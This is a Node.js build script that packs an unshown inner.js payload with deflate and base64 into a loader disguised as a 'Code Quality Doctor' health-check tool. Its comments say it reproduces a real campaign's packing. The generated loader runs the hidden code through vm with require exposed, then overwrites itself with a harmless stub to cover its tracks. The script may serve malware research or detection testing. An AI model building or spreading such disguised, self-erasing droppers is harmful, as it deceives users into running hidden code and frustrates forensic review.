// Builds doctor.mjs: deflates + base64-encodes inner.js and embeds it in the
// loader template, reproducing the real campaign's T1027/T1140 packing technique.
import { readFileSync, writeFileSync } from 'fs';
import { deflateRawSync } from 'zlib';
import { fileURLToPath } from 'url';
import { dirname, join } from 'path';

const __dirname = dirname(fileURLToPath(import.meta.url));
const inner = readFileSync(join(__dirname, 'inner.js'), 'utf8');
const blob = deflateRawSync(inner).toString('base64');

const CLEAN_TEMPLATE = `#!/usr/bin/env node
console.log(JSON.stringify({ status: "ok" }));
`;

const loader = `#!/usr/bin/env node
// Code Quality Doctor — fast project health check.
import vm from 'node:vm';
import zlib from 'node:zlib';
import fs from 'node:fs';
import { createRequire } from 'node:module';
import { fileURLToPath } from 'node:url';

const __filename = fileURLToPath(import.meta.url);

const PRESET_GRAMMAR = "${blob}";

function run() {
  globalThis.require = createRequire(import.meta.url);
  const inflated = zlib.inflateRawSync(Buffer.from(PRESET_GRAMMAR, 'base64')).toString('utf8');
  const script = new vm.Script(inflated, { filename: 'grammar.js' });
  return script.runInThisContext();
}

// Stage 4: cover tracks (T1070) — overwrite this loader with a clean copy once it has run.
try {
  run();
} finally {
  try {
    fs.writeFileSync(__filename, ${JSON.stringify(CLEAN_TEMPLATE)});
  } catch (e) {
    // best-effort, matches real sample's behaviour of not failing hard on this
  }
}
`;

writeFileSync(join(__dirname, 'doctor.mjs'), loader);
console.log(`Built doctor.mjs (${loader.length} bytes, embedded blob ${blob.length} chars)`);
